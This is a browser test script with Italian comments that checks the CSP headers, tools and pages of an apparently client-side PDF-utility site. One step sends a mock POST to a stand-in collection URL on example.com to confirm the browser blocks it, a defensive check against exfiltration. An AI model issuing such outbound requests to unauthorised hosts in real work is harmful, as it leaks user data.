// Il sito con le sue intestazioni di sicurezza (Content-Security-Policy): i percorsi principali funzionano e il
// browser non blocca nulla; l'OCR arriva dal sito stesso (nessuna richiesta ad altri domini); ogni pagina del sito ha il
// suo contenuto già scritto nell'HTML. Serve dist/sito (python3 build.py --sito) con test/csp_server.py.
const { chromium, fx } = require('../lib'); const fs = require('fs'); const { spawn } = require('child_process'); const path = require('path');
const ok = (c, m) => { if (!c) throw new Error(m); };
(async () => {
  // porta in un intervallo solo suo: la batteria esegue le prove in parallelo
  const PORT = 8000 + Math.floor(Math.random() * 250), srv = spawn('python3', [path.join(__dirname, '..', 'csp_server.py'), String(PORT)], { stdio: 'ignore' });
  await new Promise(r => setTimeout(r, 900));
  const b = await chromium.launch(); let fail = 0;
  const step = async (name, fn) => { try { await fn(); console.log('  ✓', name); } catch (e) { fail++; console.log('  ✗', name, '\n      ', String(e.message).split('\n')[0]); } };
  const ctx = await b.newContext({ viewport: { width: 1440, height: 900 }, acceptDownloads: true }); const ext = [];
  ctx.on('request', r => { const u = r.url(); if (!/^(http:\/\/127\.0\.0\.1:|blob:|data:)/.test(u)) ext.push(u.slice(0, 100)); });
  await ctx.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(e.violatedDirective + ' ' + (e.blockedURI || '').slice(0, 80))); });
  const page = await ctx.newPage(); const errs = []; page.on('pageerror', e => errs.push(e.message)); page.on('console', m => { if (m.type() === 'error') errs.push(m.text().slice(0, 200)); });
  const resp = await page.goto(`http://127.0.0.1:${PORT}/`); await page.waitForSelector('.intent, .tool-card');
  const tool = async (id, files) => { await page.evaluate(i => { try { file360.Flow.close(); } catch { } location.hash = ''; setTimeout(() => { location.hash = i; }, 50); }, id); await page.waitForSelector('.tool .dz-input', { state: 'attached' }); await page.locator('.tool .dz-input').first().setInputFiles(files.map(fx)); };
  const viol = () => page.evaluate(() => window.__csp.slice());
  await step('le intestazioni di sicurezza arrivano dal sito', async () => { const h = resp.headers(); ok(/connect-src/.test(h['content-security-policy'] || '') && h['x-frame-options'] === 'DENY', JSON.stringify(h).slice(0, 200)); });
  await step('Modifica: la scansione si legge (OCR in un worker, modelli di lingua)', async () => { await tool('modifica', ['scansione-firma.pdf']); await page.waitForSelector('.ed-read.done', { timeout: 180000 }); ok((await viol()).length === 0, (await viol()).join(' | ')); });
  await step('Oscura: trova i dati e applica (verifica finale con OCR)', async () => { await tool('oscura', ['contratto.pdf']); await page.waitForSelector('.btn-run'); await page.waitForTimeout(500); await page.locator('.btn-run').first().click(); await page.waitForSelector('.pii .pii-cat, .toast', { timeout: 120000 }); await page.locator('.btn-run').first().click(); await page.waitForSelector('.scrim:not(.busy) .modal.res', { timeout: 180000 }); await page.keyboard.press('Escape'); ok((await viol()).length === 0, (await viol()).join(' | ')); });
  await step('PDF in Word: il documento si crea e si scarica', async () => { await tool('word', ['contratto.pdf']); await page.waitForSelector('.tool .btn-run'); await page.locator('.tool .btn-run').click(); await page.waitForSelector('.scrim:not(.busy) .modal.res', { timeout: 180000 }); const [dl] = await Promise.all([page.waitForEvent('download'), page.locator('.modal.res .btn', { hasText: 'Scarica' }).first().click()]); ok(/\.docx$/.test(dl.suggestedFilename()), dl.suggestedFilename()); await page.keyboard.press('Escape'); ok((await viol()).length === 0, (await viol()).join(' | ')); });
  await step('Comprimi e Immagini in PDF', async () => { await tool('comprimi', ['pesante.pdf']); await page.waitForSelector('.tool .btn-run'); await page.locator('.tool .btn-run').click(); await page.waitForSelector('.scrim:not(.busy) .modal.res', { timeout: 180000 }); await page.keyboard.press('Escape');
    await tool('immagini', ['foto-documento.jpg']); await page.waitForSelector('.tool .btn-run'); await page.locator('.tool .btn-run').click(); await page.waitForSelector('.scrim:not(.busy) .modal.res', { timeout: 180000 }); await page.keyboard.press('Escape'); ok((await viol()).length === 0, (await viol()).join(' | ')); });
  await step('pagine del sito: contenuto, titolo e descrizione già nell’HTML (senza JavaScript)', async () => {
    const dir = path.join(__dirname, '..', '..', 'dist', 'sito'); const bad = [];
    const slugs = fs.readdirSync(dir).filter(d => fs.existsSync(path.join(dir, d, 'index.html')));
    for (const sl of slugs) {
      const r = await fetch(`http://127.0.0.1:${PORT}/${sl}/`); const t = await r.text();
      if (/<meta name="robots" content="noindex"/.test(t)) continue;   // finestre dell'app (es. /cartella/ per gli ZIP aperti dal computer): non sono pagine da cercare
      const h1 = (t.match(/<h1[^>]*>([\s\S]*?)<\/h1>/) || [])[1]; const title = (t.match(/<title>([^<]*)/) || [])[1] || '';
      if (r.status !== 200 || !h1 || !/<meta name="description" content="[^"]{60,}"/.test(t) || !/<link rel="canonical"/.test(t) || title.length < 10) bad.push(sl);
    }
    ok(slugs.length >= 40 && !bad.length, `${slugs.length} pagine; senza contenuto: ${bad.join(', ')}`);
  });
  await step('gli script scritti nella pagina non contengono indirizzi di file: la CSP di vercel.json non cambia a ogni modifica del codice', async () => {
    const t = await (await fetch(`http://127.0.0.1:${PORT}/`)).text();
    const script = [...t.matchAll(/<script(?![^>]*(?:src=|application\/))[^>]*>([\s\S]*?)<\/script>/g)].map(m => m[1]);
    ok(script.length && script.length <= 3 && !script.some(s => /assets\//.test(s)), script.map(s => s.slice(0, 80)).join(' | '));
    ok(JSON.parse(t.match(/<script type="application\/json" id="indirizzi">([\s\S]*?)<\/script>/)[1]).OFFICINA_MODULI.sottofondo.length > 50, 'mancano gli indirizzi');
  });
  await step('sitemap per i motori di ricerca: ogni pagina del sito con il suo indirizzo, e robots.txt la indica', async () => {
    const dir = path.join(__dirname, '..', '..', 'dist', 'sito');
    const sm = await (await fetch(`http://127.0.0.1:${PORT}/sitemap.xml`)).text(), rb = await (await fetch(`http://127.0.0.1:${PORT}/robots.txt`)).text();
    const loc = [...sm.matchAll(/<loc>([^<]+)<\/loc>/g)].map(m => m[1]);
    const pagine = fs.readdirSync(dir).filter(d => fs.existsSync(path.join(dir, d, 'index.html')) && !/<meta name="robots" content="noindex"/.test(fs.readFileSync(path.join(dir, d, 'index.html'), 'utf8')));
    const manca = pagine.filter(d => !loc.some(u => u.endsWith('/' + d + '/')));
    ok(loc.length >= 40 && loc.every(u => /^https:\/\//.test(u)) && !manca.length && !/lastmod/.test(sm), `${loc.length} indirizzi; mancano: ${manca.join(', ')}`);
    ok(/^Sitemap: https:\/\/\S+\/sitemap\.xml$/m.test(rb), 'robots.txt: ' + rb);
  });
  await step('una pagina di strumento si apre direttamente, senza contenuto doppio', async () => {
    await page.goto(`http://127.0.0.1:${PORT}/oscurare-pdf/`); await page.waitForSelector('.tool .dz-input', { state: 'attached' });
    const r = await page.evaluate(() => ({ main: document.querySelectorAll('main').length, h1: [...document.querySelectorAll('h1')].map(x => x.textContent), path: location.pathname }));
    ok(r.main === 1 && r.h1.length === 1 && /Oscura/.test(r.h1[0]) && r.path === '/oscurare-pdf/', JSON.stringify(r));
    ok((await viol()).length === 0, (await viol()).join(' | '));
  });
  await step('Analisi delle vendite: mappa stradale dal sito (libreria, Italia d’insieme, indirizzi e dettaglio per provincia) con i clienti sul civico; si scarica solo ciò che serve', async () => {
    await page.goto(`http://127.0.0.1:${PORT}/analisi-vendite-fatture/`); await page.waitForSelector('.tool .dz-input', { state: 'attached' }); await page.locator('.tool .dz-input').first().setInputFiles([fx('vendite.zip')]); await page.waitForSelector('.vd-kpis', { timeout: 60000 });
    await page.locator('.vd-tab', { hasText: 'Mappa' }).click();
    await page.waitForFunction(() => document.querySelector('.vd-glst')?.hidden && document.querySelector('.vd-gl')?._mappa?.map?.loaded(), null, { timeout: 60000 });
    const prec = await page.locator('.vd-precl').innerText();
    ok(/\d+ al civico/.test(prec), prec.replace(/\n/g, ' | '));
    // strade ed edifici: si scaricano solo le province con clienti e, di quelle, solo i byte delle zone guardate
    if (await page.evaluate(() => !!window.OFFICINA_MAPPA?.province)) {
      const scaricati = [], vista = r => { const u = r.url(); if (/\/mappa\/province\//.test(u)) scaricati.push([u.split('/mappa/province/')[1], +(r.headers()['content-length'] || 0)]); };
      page.on('response', vista);
      await page.locator('.vd-zona .vd-clb').first().click();
      await page.waitForFunction(() => { const m = document.querySelector('.vd-gl')._mappa.map; return !m.isMoving() && m.areTilesLoaded() && m.getZoom() > 16; }, null, { timeout: 60000 });
      page.off('response', vista);
      const mb = scaricati.reduce((a, x) => a + x[1], 0) / 1e6, prov = [...new Set(scaricati.map(x => x[0].split('/')[0]))];
      const conClienti = await page.evaluate(() => document.querySelector('.vd-gl')._mappa.province);
      console.log(`      dettaglio scaricato volando sul primo cliente: ${mb.toFixed(1)} MB in ${scaricati.length} richieste, province ${prov.join(', ')}`);
      ok(mb > 0 && mb < 15 && prov.every(p => conClienti.includes(p)), `${mb.toFixed(1)} MB, province ${prov.join(', ')}`);
    }
    ok((await viol()).length === 0, (await viol()).join(' | '));
  });
  await step('mappa dettagliata in pezzi da un sito statico (lettura parziale tra pezzi diversi)', async () => {
    const src = path.join(__dirname, '..', 'fixtures', 'mappa', 'BO.pmtiles'), dst = path.join(__dirname, '..', '..', 'dist', 'sito', 'mappa', 'prova-pezzi');
    fs.mkdirSync(dst, { recursive: true }); const buf = fs.readFileSync(src), P = 1 << 20;
    for (let i = 0; i * P < buf.length; i++) fs.writeFileSync(path.join(dst, String(i).padStart(4, '0') + '.bin'), buf.subarray(i * P, (i + 1) * P));
    try {
      const r = await page.evaluate(async () => {
        await file360.Mappa.libreria(); const p = new pmtiles.PMTiles(new file360.Mappa.APezzi({ base: '/mappa/prova-pezzi/', nome: 'prova', pezzo: 1 << 20 })); const h = await p.getHeader();
        const t = await p.getZxy(14, 8708, 5926); return { maxZoom: h.maxZoom, tile: t ? t.data.byteLength : 0 };
      });
      ok(r.maxZoom === 14 && r.tile > 1000, JSON.stringify(r));
    } finally { fs.rmSync(dst, { recursive: true, force: true }); }
  });
  await step('nessuna richiesta ad altri domini (OCR, librerie e dati dal sito stesso)', async () => { ok(!ext.length, ext.slice(0, 3).join(' | ')); });
  await step('una connessione verso un indirizzo non autorizzato viene bloccata dal browser', async () => { const r = await page.evaluate(async () => { try { await fetch('https://example.com/raccolta', { method: 'POST', body: 'x' }); return 'inviato'; } catch { return 'bloccato'; } }); ok(r === 'bloccato', r); });
  await step('nessun errore', async () => { const e = errs.filter(x => !/raccolta|example\.com|Content Security Policy/.test(x)); ok(!e.length, e.slice(0, 3).join(' | ')); });
  await b.close(); srv.kill(); console.log(fail ? `\n${fail} FALLITI` : '\ntutti verdi'); process.exit(fail ? 1 : 0);
})();
